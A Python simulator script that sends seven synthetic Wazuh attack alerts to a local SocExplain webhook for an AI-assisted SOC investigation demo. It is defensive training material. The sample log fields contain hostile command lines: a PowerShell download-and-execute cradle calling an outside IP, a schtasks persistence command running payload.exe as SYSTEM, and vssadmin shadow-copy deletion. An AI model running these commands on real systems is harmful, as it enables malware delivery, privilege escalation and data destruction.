#!/usr/bin/env python3
"""
SocExplain Live Mode Simulator
================================
Replays the 7 built-in attack scenarios as realistic Wazuh alert payloads,
sending them to the SocExplain webhook endpoint so they appear in the Live tab.

No Wazuh Docker stack required. The backend uses the existing scenario JSON
files as a fallback log store, so investigations run with full tool results.

Usage (from project root):
    python wazuh/simulate.py                    # send all 7 alerts, 8s apart
    python wazuh/simulate.py --interval 15      # 15s between alerts
    python wazuh/simulate.py --scenario 01      # only scenario 01
    python wazuh/simulate.py --loop             # repeat forever
    python wazuh/simulate.py --url http://...   # custom backend URL

After running, open the SOC-Explain UI → Live tab to see the alerts.
Click any alert to trigger a full AI investigation.
"""
import argparse
import json
import os
import sys
import time
import urllib.request
import urllib.error
from datetime import datetime, timezone
from pathlib import Path

# Ensure UTF-8 output on Windows
if hasattr(sys.stdout, "reconfigure"):
    sys.stdout.reconfigure(encoding="utf-8", errors="replace")

# ── Scenario → Wazuh alert templates ────────────────────────────────────────
# Each entry maps a scenario JSON file to a realistic Wazuh alert envelope.
# The _demo_scenario_id field is picked up by WazuhAlertMapper and used as
# the fallback scenario for tool queries when OpenSearch is not available.

SCENARIO_TEMPLATES = [
    {
        "_name": "Password Spray → Account Takeover",
        "id": "1711100001.00001",
        "rule": {
            "level": 12,
            "id": "5551",
            "description": "Multiple authentication failures for the same user from a single source",
            "groups": ["authentication_failed", "sshd", "brute_force"],
            "mitre": {
                "id": ["T1110", "T1110.003", "T1078"],
                "tactic": ["Credential Access", "Defense Evasion"],
                "technique": ["Brute Force", "Password Spraying", "Valid Accounts"],
            },
        },
        "agent": {"id": "001", "name": "CORP-DC01", "ip": "10.10.0.5"},
        "manager": {"name": "wazuh.manager"},
        "data": {
            "_demo_scenario_id": "01_password_spray",
            "srcip": "185.220.101.47",
            "srcuser": "j.morrison",
            "dstuser": "j.morrison",
        },
        "location": "/var/log/auth.log",
        "decoder": {"name": "sshd"},
        "full_log": "Failed password for j.morrison from 185.220.101.47 port 22 ssh2 (attempt 47)",
    },
    {
        "_name": "Lateral Movement via RDP",
        "id": "1711200002.00002",
        "rule": {
            "level": 10,
            "id": "60204",
            "description": "Windows: Anomalous RDP connection from internal host to server",
            "groups": ["windows", "rdp", "lateral_movement"],
            "mitre": {
                "id": ["T1021.001", "T1570"],
                "tactic": ["Lateral Movement"],
                "technique": ["Remote Desktop Protocol", "Lateral Tool Transfer"],
            },
        },
        "agent": {"id": "002", "name": "CORP-SQL01", "ip": "10.10.3.10"},
        "manager": {"name": "wazuh.manager"},
        "data": {
            "_demo_scenario_id": "02_lateral_movement",
            "srcip": "10.10.2.88",
            "srcuser": "svc_backup",
            "dstuser": "svc_backup",
            "win": {
                "system": {"eventID": "4624"},
                "eventdata": {
                    "logonType": "10",
                    "ipAddress": "10.10.2.88",
                    "targetUserName": "svc_backup",
                },
            },
        },
        "location": "EventChannel",
        "decoder": {"name": "windows_eventchannel"},
        "full_log": "An account was successfully logged on. Logon Type: RemoteInteractive. Source: 10.10.2.88",
    },
    {
        "_name": "Data Exfiltration via C2",
        "id": "1711300003.00003",
        "rule": {
            "level": 11,
            "id": "87101",
            "description": "Outbound data transfer exceeding 500MB to external IP — possible exfiltration",
            "groups": ["firewall", "ids", "data_exfiltration"],
            "mitre": {
                "id": ["T1041", "T1048", "T1071.001"],
                "tactic": ["Exfiltration"],
                "technique": ["Exfiltration Over C2 Channel", "Exfiltration Over Alternative Protocol"],
            },
        },
        "agent": {"id": "003", "name": "CORP-WS-077", "ip": "10.10.5.77"},
        "manager": {"name": "wazuh.manager"},
        "data": {
            "_demo_scenario_id": "03_data_exfiltration",
            "srcip": "10.10.5.77",
            "dstip": "45.33.32.156",
            "dstport": "443",
            "bytes_sent": "548117504",
            "bytes_received": "1024",
            "proto": "TCP",
            "srcuser": "r.chen",
        },
        "location": "pf",
        "decoder": {"name": "firewall"},
        "full_log": "BLOCK OUT TCP 10.10.5.77:49812 -> 45.33.32.156:443 bytes=548117504",
    },
    {
        "_name": "Privilege Escalation via Scheduled Task",
        "id": "1711400004.00004",
        "rule": {
            "level": 12,
            "id": "92201",
            "description": "Windows: Scheduled task created by non-privileged account — possible privilege escalation",
            "groups": ["windows", "sysmon", "privilege_escalation"],
            "mitre": {
                "id": ["T1053.005", "T1548.002", "T1547.001"],
                "tactic": ["Privilege Escalation", "Persistence"],
                "technique": ["Scheduled Task/Job", "Abuse Elevation Control Mechanism", "Boot or Logon Autostart Execution"],
            },
        },
        "agent": {"id": "004", "name": "CORP-WS-033", "ip": "10.10.6.33"},
        "manager": {"name": "wazuh.manager"},
        "data": {
            "_demo_scenario_id": "04_privilege_escalation",
            "srcip": "10.10.6.33",
            "srcuser": "t.brooks",
            "win": {
                "system": {"eventID": "4698"},
                "eventdata": {
                    "subjectUserName": "t.brooks",
                    "taskName": "\\Microsoft\\Windows\\UpdateCheck",
                    "taskContent": "schtasks /create /tn UpdateCheck /tr C:\\Users\\t.brooks\\AppData\\Local\\Temp\\payload.exe /sc ONLOGON /ru SYSTEM",
                },
            },
        },
        "location": "EventChannel",
        "decoder": {"name": "windows_eventchannel"},
        "full_log": "A scheduled task was created. Task Name: \\Microsoft\\Windows\\UpdateCheck. Created by: t.brooks",
    },
    {
        "_name": "Phishing → Malware Execution Chain",
        "id": "1711500005.00005",
        "rule": {
            "level": 15,
            "id": "92501",
            "description": "Windows: Malicious macro execution detected — PowerShell spawned by Office process",
            "groups": ["windows", "sysmon", "malware", "phishing"],
            "mitre": {
                "id": ["T1566.001", "T1059.001", "T1105", "T1071.001", "T1204.002"],
                "tactic": ["Initial Access", "Execution", "Command and Control"],
                "technique": ["Phishing: Spearphishing Attachment", "Command and Scripting Interpreter: PowerShell", "Ingress Tool Transfer"],
            },
        },
        "agent": {"id": "005", "name": "CORP-WS-055", "ip": "10.10.7.55"},
        "manager": {"name": "wazuh.manager"},
        "data": {
            "_demo_scenario_id": "05_phishing_malware",
            "srcip": "10.10.7.55",
            "srcuser": "m.walsh",
            "win": {
                "system": {"eventID": "1"},
                "eventdata": {
                    "image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
                    "parentImage": "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE",
                    "commandLine": "powershell.exe -NoP -NonI -W Hidden -Exec Bypass -c \"IEX(New-Object Net.WebClient).DownloadString('http://185.220.101.47/stage2.ps1')\"",
                    "user": "m.walsh",
                },
            },
        },
        "location": "Microsoft-Windows-Sysmon/Operational",
        "decoder": {"name": "windows_eventchannel"},
        "full_log": "Process Create: powershell.exe, Parent: WINWORD.EXE, CommandLine: IEX(New-Object Net.WebClient)...",
    },
    {
        "_name": "Kerberoasting → Domain Compromise",
        "id": "1711600006.00006",
        "rule": {
            "level": 12,
            "id": "60210",
            "description": "Windows: Multiple Kerberos TGS requests with RC4 encryption — possible Kerberoasting",
            "groups": ["windows", "kerberos", "credential_access"],
            "mitre": {
                "id": ["T1558.003", "T1003.006", "T1078.002", "T1087.002"],
                "tactic": ["Credential Access", "Discovery"],
                "technique": ["Steal or Forge Kerberos Tickets: Kerberoasting",
                              "OS Credential Dumping: DCSync", "Account Discovery: Domain Account"],
            },
        },
        "agent": {"id": "001", "name": "CORP-DC01", "ip": "10.10.0.5"},
        "manager": {"name": "wazuh.manager"},
        "data": {
            "_demo_scenario_id": "06_kerberoasting",
            "srcip": "10.10.7.55",
            "srcuser": "m.foster",
            "dstuser": "svc_sql",
            "win": {
                "system": {"eventID": "4769"},
                "eventdata": {
                    "ticketEncryptionType": "0x17",
                    "serviceName": "svc_sql",
                    "ipAddress": "10.10.7.55",
                    "targetUserName": "m.foster",
                },
            },
        },
        "location": "EventChannel",
        "decoder": {"name": "windows_eventchannel"},
        "full_log": "A Kerberos service ticket was requested. Service Name: svc_sql. "
                    "Ticket Encryption Type: 0x17 (RC4). Client Address: 10.10.7.55",
    },
    {
        "_name": "Ransomware Deployment via Living-off-the-Land",
        "id": "1711700007.00007",
        "rule": {
            "level": 15,
            "id": "92650",
            "description": "Windows: Shadow copies deleted via vssadmin followed by mass file modification — ransomware",
            "groups": ["windows", "sysmon", "ransomware"],
            "mitre": {
                "id": ["T1486", "T1490", "T1562.001", "T1059.001", "T1021.002"],
                "tactic": ["Impact", "Defense Evasion", "Lateral Movement"],
                "technique": ["Data Encrypted for Impact", "Inhibit System Recovery",
                              "Impair Defenses: Disable or Modify Tools"],
            },
        },
        "agent": {"id": "006", "name": "CORP-FILE01", "ip": "10.10.1.20"},
        "manager": {"name": "wazuh.manager"},
        "data": {
            "_demo_scenario_id": "07_ransomware",
            "srcip": "10.10.4.23",
            "srcuser": "p.alvarez",
            "win": {
                "system": {"eventID": "1"},
                "eventdata": {
                    "image": "C:\\\\Windows\\\\System32\\\\vssadmin.exe",
                    "parentImage": "C:\\\\Windows\\\\System32\\\\cmd.exe",
                    "commandLine": "vssadmin.exe delete shadows /all /quiet",
                    "user": "p.alvarez",
                },
            },
        },
        "location": "Microsoft-Windows-Sysmon/Operational",
        "decoder": {"name": "windows_eventchannel"},
        "full_log": "Process Create: vssadmin.exe delete shadows /all /quiet, Parent: cmd.exe, User: p.alvarez",
    },
]


# ── Helper ───────────────────────────────────────────────────────────────────

def _build_payload(template: dict) -> dict:
    """Clone template and inject a fresh timestamp."""
    payload = json.loads(json.dumps(template))  # deep copy
    payload["timestamp"] = datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%S.000+0000")
    # Make the alert ID unique per run so it doesn't de-dup in the UI
    payload["id"] = f"{template['id'].split('.')[0]}.{int(time.time() * 1000) % 100000:05d}"
    # Remove internal _name key
    payload.pop("_name", None)
    return payload


def _post_alert(url: str, payload: dict, timeout: int = 10) -> dict:
    data = json.dumps(payload, ensure_ascii=False).encode("utf-8")
    req = urllib.request.Request(
        url,
        data=data,
        headers={"Content-Type": "application/json", "User-Agent": "SocExplain-Simulator/1.0"},
        method="POST",
    )
    with urllib.request.urlopen(req, timeout=timeout) as resp:
        return json.loads(resp.read().decode())


def _color(code: int, text: str) -> str:
    return f"\033[{code}m{text}\033[0m"


def _severity_color(level: int) -> int:
    if level >= 12:
        return 91   # bright red
    if level >= 8:
        return 93   # bright yellow
    return 94       # bright blue


# ── Main ─────────────────────────────────────────────────────────────────────

def main():
    parser = argparse.ArgumentParser(
        description="SocExplain Live Mode Simulator — fires scenario alerts to the webhook",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog=__doc__,
    )
    parser.add_argument("--url", default="http://localhost:8000/api/webhook/wazuh",
                        help="SocExplain webhook URL (default: http://localhost:8000/api/webhook/wazuh)")
    parser.add_argument("--interval", type=float, default=8.0,
                        help="Seconds between alerts (default: 8)")
    parser.add_argument("--scenario", default=None,
                        help="Only fire a specific scenario by prefix, e.g. '01' or '05'")
    parser.add_argument("--loop", action="store_true",
                        help="Repeat the alert sequence forever")
    parser.add_argument("--once", action="store_true",
                        help="Send all alerts at once with no delay (for testing)")
    args = parser.parse_args()

    templates = SCENARIO_TEMPLATES
    if args.scenario:
        prefix = args.scenario.strip()
        templates = [
            t for t in SCENARIO_TEMPLATES
            if t["data"].get("_demo_scenario_id", "").startswith(prefix)
        ]
        if not templates:
            print(_color(91, f"No scenario matches prefix '{prefix}'"))
            print("Available scenarios:")
            for t in SCENARIO_TEMPLATES:
                print(f"  {t['data']['_demo_scenario_id']}  —  {t['_name']}")
            sys.exit(1)

    print(_color(96, "\n  SOC-Explain Live Mode Simulator"))
    print(_color(90, f"  Webhook: {args.url}"))
    print(_color(90, f"  Interval: {args.interval}s | Loop: {args.loop} | Scenarios: {len(templates)}\n"))

    run = 0
    while True:
        run += 1
        if run > 1:
            print(_color(90, f"\n─── Loop {run} ───────────────────────────────"))

        for i, template in enumerate(templates):
            name = template["_name"]
            level = template["rule"]["level"]
            scenario_id = template["data"]["_demo_scenario_id"]
            mitre_ids = template["rule"]["mitre"]["id"]

            col = _severity_color(level)
            print(_color(col, f"  >> [{i+1}/{len(templates)}] {name}"))
            print(_color(90,  f"      rule level={level}  scenario={scenario_id}"))
            print(_color(90,  f"      mitre={', '.join(mitre_ids)}"))

            payload = _build_payload(template)

            try:
                resp = _post_alert(args.url, payload)
                alert_id = resp.get("alert_id", "?")
                subs = resp.get("subscribers", 0)
                print(_color(92, f"      ✓ Accepted  id={alert_id}  subscribers={subs}"))
            except urllib.error.URLError as exc:
                print(_color(91, f"      ✗ Failed: {exc.reason}"))
                print(_color(91, f"        Is the backend running? (uvicorn app.main:app --reload)"))
                sys.exit(1)
            except Exception as exc:
                print(_color(91, f"      ✗ Error: {exc}"))

            if not args.once and i < len(templates) - 1:
                print(_color(90, f"      ... next alert in {args.interval}s..."))
                time.sleep(args.interval)

        if not args.loop:
            break

        print(_color(90, f"\n  ... Cycle complete. Next cycle in {args.interval}s..."))
        time.sleep(args.interval)

    print(_color(92, "\n  Done. Open the Live tab in SOC-Explain to investigate.\n"))


if __name__ == "__main__":
    main()
